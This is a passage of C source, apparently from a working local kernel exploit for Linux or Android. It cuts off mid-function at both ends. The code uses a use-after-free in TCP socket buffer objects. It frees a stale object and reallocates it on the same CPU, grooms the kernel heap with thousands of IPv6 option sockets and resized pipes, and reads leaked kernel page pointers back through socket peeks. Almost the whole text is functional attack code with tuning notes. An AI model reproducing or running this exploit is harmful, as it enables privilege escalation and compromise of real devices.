		return NULL;
	}
	/* Phase 2: close q_fd (freeing the stale fclone object) and send B
	 * on the same CPU with no scheduling point in between, so B's fclone
	 * allocation pops the just-freed object from q_cpu's per-CPU
	 * freelist instead of another object from a different slab. */
	if (argument->close_fd >= 0) {
		struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
		int fd = argument->close_fd;

		argument->close_fd = -1;
		if (setsockopt(fd, SOL_SOCKET, SO_LINGER, &abortive,
			       sizeof(abortive)) != 0 ||
		    close(fd) != 0) {
			atomic_store_explicit(&argument->error, errno,
					      memory_order_release);
			atomic_store_explicit(&argument->b_done, 1,
					      memory_order_release);
			return NULL;
		}
		atomic_store_explicit(&argument->q_closed, 1,
				      memory_order_release);
	}
	error_number = send_once(argument->pair->tx, behind, sizeof(behind));
	if (error_number == 0)
		(void)recv(argument->pair->rx, &byte, sizeof(byte),
			   MSG_PEEK | MSG_DONTWAIT);
	else
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	while (atomic_load_explicit(&argument->release,
				    memory_order_acquire) == 0)
		(void)distinct_futex_wait(&argument->release, 0);
	return NULL;

preparation_failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->l_done, 1, memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	return NULL;
}

/* Honor app domain: no thread can pin itself, so find any worker scheduled
 * on the CPU where the Q lane actually allocated its skbs.  That worker
 * closes q_fd, sends the aux B segment, and peeks aux.rx on the same CPU
 * with no intervening sleep. */
#define Q_SEND_SPREAD_WORKERS 18U
struct q_close_b_arg {
	struct full_leak_stage *stage;
	int target_cpu;
	unsigned int id;
	pid_t tid;
	int won;
	int cpu0;
	int cpu1;
	int cpu_claim;
	int cpu_after_l;
	int cpu_after_b;
	int do_l;
	int wait_release;
};

struct q_close_b_group {
	pthread_t tids[Q_SEND_SPREAD_WORKERS];
	struct q_close_b_arg args[Q_SEND_SPREAD_WORKERS];
	int created[Q_SEND_SPREAD_WORKERS];
};

static atomic_int g_q_close_b_claimed;

static void *q_close_b_worker(void *opaque)
{
	struct q_close_b_arg *w = opaque;
	struct distinct_aux_arg *a = &w->stage->aux_argument;
	uint64_t deadline = monotonic_ns() + UINT64_C(3000000000);

	w->tid = (pid_t)syscall(SYS_gettid);
	w->cpu0 = sched_getcpu();
	w->cpu_claim = -1;
	w->cpu_after_l = -1;
	w->cpu_after_b = -1;
	while (monotonic_ns() < deadline &&
	       !atomic_load_explicit(&g_q_close_b_claimed,
				     memory_order_acquire) &&
	       !stopping()) {
		if (sched_getcpu() == w->target_cpu) {
			int expected = 0;

			if (atomic_compare_exchange_strong(
				    &g_q_close_b_claimed, &expected, 1)) {
				int err = 0;

				w->won = 1;
				w->cpu_claim = sched_getcpu();
				if (w->do_l) {
					unsigned char lost[FULL_LEAK_LOST_SIZE];

					memset(lost, 'L', sizeof(lost));
					err = send_once(a->pair->tx, lost,
							sizeof(lost));
					if (err == 0)
						atomic_store_explicit(
							&a->l_done, 1,
							memory_order_release);
					w->cpu_after_l = sched_getcpu();
				}
				if (err == 0 && a->close_fd >= 0) {
					struct linger abortive = { 1, 0 };
					int fd = a->close_fd;

					a->close_fd = -1;
					if (setsockopt(fd, SOL_SOCKET,
						       SO_LINGER, &abortive,
						       sizeof(abortive)) != 0 ||
					    close(fd) != 0)
						err = errno ? errno : EIO;
					else
						atomic_store_explicit(
							&a->q_closed, 1,
							memory_order_release);
				}
				if (err == 0) {
					unsigned char behind[FULL_LEAK_AUX_B_SIZE];
					unsigned char byte;

					memset(behind, 'B', sizeof(behind));
					err = send_once(a->pair->tx, behind,
							sizeof(behind));
					if (err == 0)
						(void)recv(a->pair->rx, &byte,
							   sizeof(byte),
							   MSG_PEEK | MSG_DONTWAIT);
				}
				w->cpu_after_b = sched_getcpu();
				if (err != 0)
					atomic_store_explicit(&a->error, err,
							      memory_order_release);
				atomic_store_explicit(&a->b_done, 1,
						      memory_order_release);
				atomic_store_explicit(&a->q_worker_done, 1,
						      memory_order_release);
				while (w->wait_release &&
				       atomic_load_explicit(&a->release,
							    memory_order_acquire) == 0 &&
				       !stopping())
					(void)distinct_futex_wait(&a->release, 0);
				break;
			}
			break;
		}
		cpu_relax_local();
	}
	w->cpu1 = sched_getcpu();
	return NULL;
}

static int full_run_q_close_b_workers(struct full_leak_stage *stage,
				      int target_cpu, int do_l)
{
	struct q_close_b_group *g;
	unsigned int i, won = 0;
	unsigned int cpu_counts[8] = { 0 };
	int win_cpu = -1, win_after_l = -1, win_after_b = -1;
	uint64_t deadline;

	g = calloc(1, sizeof(*g));
	if (g == NULL)
		return ENOMEM;
	stage->q_group = g;
	atomic_store_explicit(&g_q_close_b_claimed, 0, memory_order_release);
	for (i = 0; i < Q_SEND_SPREAD_WORKERS; i++) {
		g->args[i].stage = stage;
		g->args[i].target_cpu = target_cpu;
		g->args[i].id = i;
		g->args[i].tid = 0;
		g->args[i].cpu0 = g->args[i].cpu1 = -1;
		g->args[i].cpu_claim = -1;
		g->args[i].cpu_after_l = -1;
		g->args[i].cpu_after_b = -1;
		g->args[i].do_l = do_l;
		g->args[i].wait_release = 1;
		g->created[i] = pthread_create(&g->tids[i], NULL,
					       q_close_b_worker, &g->args[i]) == 0;
	}
	deadline = monotonic_ns() + UINT64_C(3000000000);
	while (atomic_load_explicit(&stage->aux_argument.q_worker_done,
				    memory_order_acquire) == 0 &&
	       !stopping() && monotonic_ns() < deadline)
		usleep(100);
	stage->q_worker_tid = 0;
	for (i = 0; i < Q_SEND_SPREAD_WORKERS; i++) {
		if (g->args[i].won) {
			won++;
			win_cpu = g->args[i].cpu_claim;
			win_after_l = g->args[i].cpu_after_l;
			win_after_b = g->args[i].cpu_after_b;
			if (g->args[i].tid > 0)
				stage->q_worker_tid = g->args[i].tid;
		}
		if (g->args[i].cpu0 >= 0 && g->args[i].cpu0 < 8)
			cpu_counts[g->args[i].cpu0]++;
	}
	if (atomic_load_explicit(&stage->aux_argument.q_worker_done,
				 memory_order_acquire) == 0) {
		atomic_store_explicit(&stage->aux_argument.error, ETIMEDOUT,
				      memory_order_release);
		atomic_store_explicit(&stage->aux_argument.b_done, 1,
				      memory_order_release);
	}
	fprintf(stderr,
		"Q_CLOSE_B_SPREAD target=%d do_l=%d won=%u win_cpu=%d after_l=%d after_b=%d workers=%u done=%d q_closed=%d cpus=%u/%u/%u/%u/%u/%u/%u/%u\n",
		target_cpu, do_l, won, win_cpu, win_after_l, win_after_b,
		Q_SEND_SPREAD_WORKERS,
		atomic_load_explicit(&stage->aux_argument.q_worker_done,
				     memory_order_acquire) ? 1 : 0,
		atomic_load_explicit(&stage->aux_argument.q_closed,
				     memory_order_acquire) ? 1 : 0,
		cpu_counts[0], cpu_counts[1], cpu_counts[2], cpu_counts[3],
		cpu_counts[4], cpu_counts[5], cpu_counts[6], cpu_counts[7]);
	return 0;
}

static void full_join_q_close_b_workers(struct full_leak_stage *stage)
{
	struct q_close_b_group *g = stage->q_group;
	unsigned int i;

	if (g == NULL)
		return;
	for (i = 0; i < Q_SEND_SPREAD_WORKERS; i++)
		if (g->created[i])
			(void)pthread_join(g->tids[i], NULL);
	free(g);
	stage->q_group = NULL;
}

/* bionic's pthread_join() returns as soon as exit_mm_release() clears the
 * child-tid futex (do_exit+0x224), while the exiting task still has to run
 * the rest of do_exit() - including dropping task_struct.task_frag.page at
 * do_exit+0x660 - before release_task() removes /proc/self/task/<tid>.
 * L and B were sent by the winning Q-worker task (unpinned path) or by the
 * aux task (pinned path), so that task's task_frag order-3 page is only
 * freed once its /proc entry disappears.  Poll it so the reclaim does not
 * depend on a fixed settle sleep being longer than thread teardown. */
static bool full_task_tid_gone(pid_t tid)
{
	char path[64];
	struct stat st;

	if (tid <= 0)
		return true;
	snprintf(path, sizeof(path), "/proc/self/task/%d", (int)tid);
	return stat(path, &st) != 0;
}

static void full_wait_task_exit(const char *tag, pid_t tid)
{
	uint64_t start = monotonic_ns();
	uint64_t deadline = start + UINT64_C(2000000000);
	bool gone;

	if (tid <= 0) {
		fprintf(stderr, "TASK_EXIT_WAIT tag=%s tid=0 gone=1 wait_us=0\n",
			tag);
		return;
	}
	while (!full_task_tid_gone(tid) && !stopping() &&
	       monotonic_ns() < deadline)
		usleep(50);
	gone = full_task_tid_gone(tid);
	fprintf(stderr,
		"TASK_EXIT_WAIT tag=%s tid=%d gone=%d wait_us=%llu\n",
		tag, (int)tid, gone ? 1 : 0,
		(unsigned long long)((monotonic_ns() - start) / UINT64_C(1000)));
	if (!gone)
		distinct_quarantine("leaked-page sender task did not exit", false);
}

static unsigned int full_resize_leak_pipes(int (*pipes)[2],
					   unsigned int made)
{
	unsigned int resized = 0;
	unsigned int i;

	int spread = getenv("SPREAD_CPUS") != NULL;
	for (i = 0; i < made && !stopping(); i++) {
		int size;
		if (spread)
			(void)pin_current_thread((int)(i & 7U));
		size = fcntl(pipes[i][1], F_SETPIPE_SZ,
			     FULL_LEAK_PIPE_SIZE);

		if (size != FULL_LEAK_PIPE_SIZE)
			break;
		resized++;
	}
	return resized;
}

static unsigned int full_retire_failed_leak_pipes(int (*pipes)[2],
						  unsigned int made)
{
	unsigned int retired = 0;
	unsigned int i;

	for (i = 0; i < made; i++) {
		int size;

		do {
			size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				     FULL_LEAK_RETIRED_PIPE_SIZE);
		} while (size < 0 && errno == EINTR);
		if (size == FULL_LEAK_RETIRED_PIPE_SIZE)
			retired++;
	}
	return retired;
}

static unsigned int full_close_retired_leak_pipes(
	struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	unsigned int i;
	unsigned int endpoint;

	for (i = 0; i < stage->pipes_made; i++) {
		for (endpoint = 0; endpoint < 2U; endpoint++) {
			if (stage->pipes[i][endpoint] < 0)
				continue;
			if (close(stage->pipes[i][endpoint]) != 0)
				distinct_quarantine("retired leak pipe close failed",
						    false);
			stage->pipes[i][endpoint] = -1;
			closed++;
		}
	}
	free(stage->pipes);
	stage->pipes = NULL;
	return closed;
}

static int full_scan_leak_payload(int descriptor, uint64_t *candidate)
{
	unsigned char data[OOO_LEN];
	uint64_t words[3] = { 0, 0, 0 };
	ssize_t received;

	{
		int fionread = -1;
		unsigned int rm = 0, bl = 0;

		(void)ioctl(descriptor, FIONREAD, &fionread);
		(void)read_socket_meminfo(descriptor, &rm, &bl);
		fprintf(stderr,
			"LEAKSCAN_BEGIN queued=%d rmem=%u bl=%u cpu=%d\n",
			fionread, rm, bl, sched_getcpu());
	}
	memset(data, 0, sizeof(data));
	received = recv(descriptor, data, sizeof(data),
			MSG_PEEK | MSG_DONTWAIT);
	if (received < 0) {
		int saved_errno = errno;
		int fionread = -1;
		unsigned int rm = 0, bl = 0;

		(void)ioctl(descriptor, FIONREAD, &fionread);
		(void)read_socket_meminfo(descriptor, &rm, &bl);
		fprintf(stderr,
			"LEAKSCAN recv_err recv=%zd errno=%d (%s) fionread=%d rmem=%u bl=%u\n",
			received, saved_errno, strerror(saved_errno),
			fionread, rm, bl);
		return saved_errno;
	}
	if (received < (ssize_t)sizeof(words)) {
		fprintf(stderr, "LEAKSCAN short recv=%zd errno=%d\n", received, errno);
		return ENODATA;
	}
	memcpy(words, data, sizeof(words));
	leak_user_page_value = words[0];
	*candidate = words[2];
	fprintf(stderr, "LEAKSCAN recv=%zd w0=0x%llx w1=0x%llx w2=0x%llx\n",
		received, (unsigned long long)words[0],
		(unsigned long long)words[1],
		(unsigned long long)words[2]);
	if (g_prof.leak_use_vmsplice) {
		/* words[0] = struct page * of our vmsplice user page U;
		 * words[1] = pipe_buffer.offset | len<<32 (0 | 1<<32). */
		if (g_prof.struct_page_size == 0 ||
		    words[0] < g_prof.vmemmap_start ||
		    words[0] >= g_prof.vmemmap_end ||
		    ((words[0] - g_prof.vmemmap_start) %
		     g_prof.struct_page_size) != 0 ||
		    words[1] != (UINT64_C(1) << 32)) {
			fprintf(stderr, "LEAKSCAN invalid vmsplice page=%#llx offlen=%#llx\n",
				(unsigned long long)words[0],
				(unsigned long long)words[1]);
			return EFAULT;
		}
	}
	return 0;
}


static int full_make_listener(struct full_exploit_stage *stage,
			      struct sockaddr_in *address)
{
	struct sockaddr_in local;
	socklen_t length = sizeof(local);
	int fd;
	int error_number;
	int one = 1;

	memset(&local, 0, sizeof(local));
	local.sin_family = AF_INET;
	local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return errno;
	stage->listener = fd;
	error_number = set_integer_option(fd, SOL_SOCKET, SO_REUSEADDR, one);
	if (error_number != 0)
		return error_number;
	if (bind(fd, (struct sockaddr *)&local, sizeof(local)) != 0)
		return errno;
	if (listen(fd, 64) != 0)
		return errno;
	if (getsockname(fd, (struct sockaddr *)&local, &length) != 0)
		return errno;
	*address = local;
	return 0;
}

static int full_establish_one_pair(struct full_socket_pair *pair,
				    int listener,
				    const struct sockaddr_in *address)
{
	int error_number;

	pair->tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (pair->tx < 0)
		return errno;
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	if (connect(pair->tx, (const struct sockaddr *)address,
		    sizeof(*address)) != 0)
		return errno;
	pair->rx = accept4(listener, NULL, NULL, SOCK_CLOEXEC);
	if (pair->rx < 0)
		return errno;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	return 0;
}

struct full_pair_worker_arg {
	struct full_socket_pair *pairs;
	unsigned int start;
	unsigned int end;
	int cpu;
	int error;
};

static void *full_pair_worker_thread(void *opaque)
{
	struct full_pair_worker_arg *w = opaque;
	struct sockaddr_in address;
	socklen_t alen = sizeof(address);
	int listener, one = 1;
	unsigned int i;

	if (w->cpu >= 0)
		(void)pin_current_thread(w->cpu);
	listener = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (listener < 0) {
		w->error = errno;
		return NULL;
	}
	if (set_integer_option(listener, SOL_SOCKET, SO_REUSEADDR, one) != 0 ||
	    bind(listener, (const struct sockaddr *)&(struct sockaddr_in){
		    .sin_family = AF_INET,
		    .sin_addr.s_addr = htonl(INADDR_LOOPBACK),
		    .sin_port = 0 }, sizeof(struct sockaddr_in)) != 0 ||
	    listen(listener, 256) != 0 ||
	    getsockname(listener, (struct sockaddr *)&address, &alen) != 0) {
		w->error = errno;
		close(listener);
		return NULL;
	}
	for (i = w->start; i < w->end; i++) {
		int err = full_establish_one_pair(&w->pairs[i], listener,
						  &address);

		if (err != 0) {
			w->error = err;
			break;
		}
	}
	close(listener);
	return NULL;
}

static int full_establish_range_parallel(struct full_socket_pair *pairs,
					 unsigned int start,
					 unsigned int end,
					 int max_threads)
{
	unsigned int n = end - start;
	unsigned int nthreads = (unsigned int)max_threads;
	unsigned int k;
	struct full_pair_worker_arg args[16];
	pthread_t tids[16];
	int created[16];
	int first_error = 0;

	if (n == 0)
		return 0;
	if (nthreads > 16U)
		nthreads = 16U;
	if (nthreads > n)
		nthreads = n;
	for (k = 0; k < nthreads; k++) {
		memset(&args[k], 0, sizeof(args[k]));
		args[k].pairs = pairs;
		args[k].start = start + n * k / nthreads;
		args[k].end = start + n * (k + 1U) / nthreads;
		args[k].cpu = (int)(k % 8U);
		created[k] = pthread_create(&tids[k], NULL,
					    full_pair_worker_thread,
					    &args[k]) == 0;
		if (!created[k])
			full_pair_worker_thread(&args[k]);
	}
	for (k = 0; k < nthreads; k++) {
		if (created[k])
			(void)pthread_join(tids[k], NULL);
		if (first_error == 0 && args[k].error != 0)
			first_error = args[k].error;
	}
	return first_error;
}

static int full_establish_pair(struct full_exploit_stage *stage,
			       const struct sockaddr_in *address,
			       unsigned int index)
{
	int error_number = full_establish_one_pair(&stage->guards[index],
						   stage->listener, address);

	if (error_number == 0)
		stage->pairs_made++;
	return error_number;
}

static unsigned long long g_full_wait_passes_last;
static unsigned long long g_full_arm_send_last_ns;
static unsigned long long g_full_arm_wait_last_ns;

static int full_wait_guards_held(struct full_socket_pair *guards,
				 unsigned int first, unsigned int end)
{
	uint64_t settled[FULL_GUARD_BITMAP_WORDS];
	uint64_t deadline_ns = deadline_after_ms(5000U);
	unsigned int remaining = end - first;
	unsigned int i;
	unsigned int passes = 0;

	g_full_wait_passes_last = 0;
	memset(settled, 0, sizeof(settled));
	while (remaining != 0U) {
		passes++;
		g_full_wait_passes_last = passes;
		for (i = first; i < end; i++) {
			struct tcp_info information;
			socklen_t size = sizeof(information);
			unsigned int bit = i - first;
			uint64_t mask = UINT64_C(1) << (bit & 63U);
			int queued = 0;

			if ((settled[bit >> 6] & mask) != 0U)
				continue;
			memset(&information, 0, sizeof(information));
			if (ioctl(guards[i].rx, FIONREAD, &queued) != 0)
				return errno;
			if (getsockopt(guards[i].tx, IPPROTO_TCP, TCP_INFO,
				       &information, &size) != 0)
				return errno;
			if (queued == 1 && information.tcpi_unacked == 0U) {
				settled[bit >> 6] |= mask;
				remaining--;
			}
		}
		if (remaining == 0U)
			break;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		sched_yield();
	}
	return 0;
}

static int full_arm_guards(struct full_socket_pair *guards,
			   unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;
	uint64_t t0 = monotonic_ns();
	uint64_t t1, t2;

	for (i = first; i < end; i++) {
		unsigned char byte = (unsigned char)i;

		error_number = send_once(guards[i].tx, &byte, sizeof(byte));
		if (error_number != 0) {
			t1 = monotonic_ns();
			g_full_arm_send_last_ns = t1 - t0;
			g_full_arm_wait_last_ns = 0;
			return error_number;
		}
	}
	t1 = monotonic_ns();
	error_number = full_wait_guards_held(guards, first, end);
	t2 = monotonic_ns();
	g_full_arm_send_last_ns = t1 - t0;
	g_full_arm_wait_last_ns = t2 - t1;
	return error_number;
}

static int full_drain_guard(struct full_socket_pair *pair)
{
	uint64_t deadline_ns = deadline_after_ms(2000U);
	unsigned char byte;

	for (;;) {
		ssize_t received = recv(pair->rx, &byte, sizeof(byte),
					MSG_DONTWAIT);

		if (received == 1)
			return 0;
		if (received < 0 && (errno == EINTR || errno == EAGAIN ||
				     errno == EWOULDBLOCK)) {
			if (interrupted != 0 || monotonic_ns() >= deadline_ns)
				return ETIMEDOUT;
			sched_yield();
			continue;
		}
		return received < 0 ? errno : ECONNRESET;
	}
}

static int full_drain_guards(struct full_socket_pair *guards,
			     unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = first; i < end; i++) {
		error_number = full_drain_guard(&guards[i]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_drain_guards_reverse(struct full_socket_pair *guards,
				     unsigned int first,
				     unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = end; i > first; i--) {
		error_number = full_drain_guard(&guards[i - 1U]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

/* Drain the bulk of the flush guards on the non-q reclaim CPUs and only
 * the last 1024 guards on q_cpu.  With large adaptive flush pools the old
 * "drain everything on q_cpu" path pushed hundreds of order-2 slab pages
 * onto q_cpu's PCP list, burying the stale fclone page below the reach of
 * the 8192-object q_cpu kmalloc-512 spray.  The last flush guards are the
 * ones that share the race active slab, so freeing them (and the post
 * guards) on q_cpu keeps the stale page near the q_cpu PCP head, while the
 * other reclaim CPUs each get their own smaller PCP batch that their
 * parallel fake spray then consumes completely. */
static int full_drain_flush_guards_spread(
	struct full_socket_pair *guards, unsigned int count, int q_cpu,
	const int *other_cpus, unsigned int nother)
{
	const unsigned int tail_on_q = 1024U;
	unsigned int bulk = count > tail_on_q ? count - tail_on_q : 0U;
	unsigned int k, i;
	int error_number;

	for (k = 0; k < nother; k++) {
		if (other_cpus[k] == q_cpu)
			continue;
		error_number = pin_current_thread(other_cpus[k]);
		if (error_number != 0)
			return error_number;
		for (i = k; i < bulk; i += nother) {
			error_number = full_drain_guard(&guards[i]);
			if (error_number != 0)
				return error_number;
		}
	}
	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		return error_number;
	for (i = bulk; i < count; i++) {
		error_number = full_drain_guard(&guards[i]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_reclaim_reserved_guards(
	struct full_socket_pair *guards,
	const int reclaim_cpus[FULL_RECLAIM_CPU_COUNT])
{
	unsigned int i;
	int error_number;
	int sleep_result;

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int remote_first = end_guard -
			FULL_REMOTE_KICK_GUARDS_PER_CPU;
		unsigned int donor_index =
			(i + 1U) % FULL_RECLAIM_CPU_COUNT;

		error_number = pin_current_thread(reclaim_cpus[donor_index]);
		if (error_number != 0)
			return error_number;
		error_number = full_drain_guards_reverse(guards, remote_first,
							 end_guard);
		if (error_number != 0)
			return error_number;
	}
	do {
		sleep_result = usleep(FULL_DEFER_SETTLE_US);
	} while (sleep_result != 0 && errno == EINTR && !stopping());
	if (sleep_result != 0)
		return errno != 0 ? errno : EIO;

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_LOCAL_TAIL_GUARDS_PER_CPU;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			return error_number;
		error_number = full_drain_guards_reverse(guards, first_guard,
							 end_guard);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static void full_cleanup_safe_leak_gate_miss(struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	int thread_error;

	atomic_store_explicit(&stage->aux_argument.phase, -1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	full_join_q_close_b_workers(stage);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("safe leak-miss aux join failed", false);
	stage->aux_joined = true;
	if (stage->aux.tx >= 0) {
		(void)close(stage->aux.tx);
		stage->aux.tx = -1;
		closed++;
	}
	if (stage->aux.rx >= 0) {
		(void)close(stage->aux.rx);
		stage->aux.rx = -1;
		closed++;
	}
}

static void full_cleanup_safe_final_gate_miss(
	struct full_exploit_stage *stage,
	int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
	bool prime_only)
{
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = {
		q_cpu, v_cpu, morph_cpu, old_cpu
	};
	unsigned int guards_drained = 0;
	unsigned int guard_fds_closed = 0;
	unsigned int i;
	int error_number;

	if (stage->pre_armed) {
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-drain CPU migration failed",
				false);
		error_number = full_drain_guards(stage->guards, 0U,
						 FULL_FIRST_DRAIN_COUNT);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-guard drain failed", false);
		guards_drained += FULL_FIRST_DRAIN_COUNT;
		error_number = full_reclaim_reserved_guards(stage->guards,
							    reclaim_cpus);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss reserved-guard reclaim failed", false);
		guards_drained += FULL_RECLAIM_CPU_COUNT *
			FULL_RECLAIM_GUARDS_PER_CPU;
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss close CPU migration failed", false);
		if (stage->flush_armed && stage->flush_guards != NULL) {
			error_number = full_wait_guards_held(
				stage->flush_guards, 0U, stage->flush_made);
			if (error_number != 0)
				distinct_quarantine(
					"final-miss flush-guard ack wait failed",
					false);
			error_number = full_drain_guards(stage->flush_guards,
							 0U,
							 stage->flush_made);
			if (error_number != 0)
				distinct_quarantine(
					"final-miss flush-guard drain failed",
					false);
			guards_drained += stage->flush_made;
		}
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0 &&
		    setsockopt(stage->guards[i].tx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard tx linger failed",
					    false);
		if (stage->guards[i].rx >= 0 &&
		    setsockopt(stage->guards[i].rx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard rx linger failed",
					    false);
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0) {
			(void)close(stage->guards[i].tx);
			stage->guards[i].tx = -1;
			guard_fds_closed++;
		}
		if (stage->guards[i].rx >= 0) {
			(void)close(stage->guards[i].rx);
			stage->guards[i].rx = -1;
			guard_fds_closed++;
		}
	}
	/* flush_guards belong to the persistent per-process pool; they were
	 * drained above and must stay open for later stages/attempts. */
	stage->flush_guards = NULL;
	stage->flush_made = 0;
	stage->flush_armed = false;
	if (stage->listener >= 0) {
		(void)close(stage->listener);
		stage->listener = -1;
		guard_fds_closed++;
	}
	free(stage->guards);
	stage->guards = NULL;
}

/* Drain kmalloc-2k free objects before the leak pipe resize.
 *
 * The leaked order-3 skb frag page only returns to buddy when it is
 * referenced by nothing else.  kmalloc-2k slabs are also order-3 (32 KiB),
 * so fresh 128 KiB pipe-ring allocations (32 * 40 = 1280 B -> kmalloc-2k)
 * are what reclaim that page.  On a fresh boot kmalloc-2k has enough free
 * objects in partial slabs that 384 kcalloc()s allocate no new slab page
 * at all; the freed page is never touched and MSG_PEEK returns the old
 * 0x42 payload.  Packing kmalloc-2k with ~4096 live IPV6_2292PKTOPTIONS
 * (1984 B payload + 64 B header = 2048 B) forces all 24 pipe-ring slabs
 * to come from newly allocated order-3 pages. */
#define FULL_LEAK_DRAIN_2K_DEFAULT 4096U
#define FULL_LEAK_DRAIN_2K_OPTLEN 1984U

struct full_2k_drain {
	int *fds;
	unsigned int count;
};

static void retain_leak_drain_fds(int *fds, unsigned int count);

static void full_2k_drain_destroy(struct full_2k_drain *drain)
{
	/* Keep the drain sockets open for the lifetime of the process.
	 * Closing them releases their 2 KiB ipv6_txoptions through kfree_rcu;
	 * those deferred frees would refill kmalloc-2k during a later leak
	 * attempt and let the pipe rings reuse recycled objects instead of
	 * requesting fresh order-3 slabs from buddy. */
	if (drain->fds != NULL && drain->count != 0)
		retain_leak_drain_fds(drain->fds, drain->count);
	else if (drain->fds != NULL)
		free(drain->fds);
	drain->fds = NULL;
	drain->count = 0;
}

static void full_2k_drain_close_now(struct full_2k_drain *drain)
{
	unsigned int i;

	if (drain->fds != NULL) {
		for (i = 0; i < drain->count; i++)
			if (drain->fds[i] >= 0)
				(void)close(drain->fds[i]);
		free(drain->fds);
	}
	drain->fds = NULL;
	drain->count = 0;
}

static void full_build_2k_drain_opt(unsigned char *opt)
{
	uint64_t len;
	uint32_t lvl, typ;

	memset(opt, 0, FULL_LEAK_DRAIN_2K_OPTLEN);
	len = 36;
	memcpy(opt + 0, &len, 8);
	lvl = IPPROTO_IPV6;
	typ = IPV6_PKTINFO;
	memcpy(opt + 8, &lvl, 4);
	memcpy(opt + 12, &typ, 4);
	len = FULL_LEAK_DRAIN_2K_OPTLEN - 40U;
	memcpy(opt + 40, &len, 8);
	lvl = 0;
	memcpy(opt + 48, &lvl, 4);
	memcpy(opt + 52, &lvl, 4);
}

static int full_2k_drain_prepare(struct full_2k_drain *drain)
{
	unsigned char opt[FULL_LEAK_DRAIN_2K_OPTLEN];
	unsigned long wanted = FULL_LEAK_DRAIN_2K_DEFAULT;
	const char *e;
	unsigned int i;

	memset(drain, 0, sizeof(*drain));
	e = getenv("LEAK_DRAIN_2K");
	if (e)
		wanted = strtoul(e, NULL, 0);
	if (wanted == 0)
		return 0;
	full_build_2k_drain_opt(opt);
	drain->fds = malloc(wanted * sizeof(int));
	if (!drain->fds)
		return ENOMEM;
	for (i = 0; i < wanted; i++) {
		int fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);

		if (fd < 0)
			break;
		if (setsockopt(fd, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, opt,
			       sizeof(opt)) != 0) {
			(void)close(fd);
			break;
		}
		drain->fds[drain->count++] = fd;
	}
	if (drain->count == 0) {
		free(drain->fds);
		drain->fds = NULL;
		return ENOMEM;
	}
	return 0;
}

struct full_post2k_arg {
	unsigned int count;
	unsigned int ok;
};

static void *full_post2k_worker(void *opaque)
{
	struct full_post2k_arg *a = opaque;
	unsigned char opt[FULL_LEAK_DRAIN_2K_OPTLEN];
	unsigned int i;

	full_build_2k_drain_opt(opt);
	a->ok = 0;
	for (i = 0; i < a->count && !stopping(); i++) {
		int fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);

		if (fd < 0)
			break;
		if (setsockopt(fd, IPPROTO_IPV6, IPV6_2292PKTOPTIONS,
			       opt, sizeof(opt)) != 0) {
			(void)close(fd);
			break;
		}
		a->ok++;
	}
	return NULL;
}

static unsigned int full_post2k_spread(unsigned long wanted)
{
#define FULL_POST2K_WORKERS 18U
	pthread_t tids[FULL_POST2K_WORKERS];
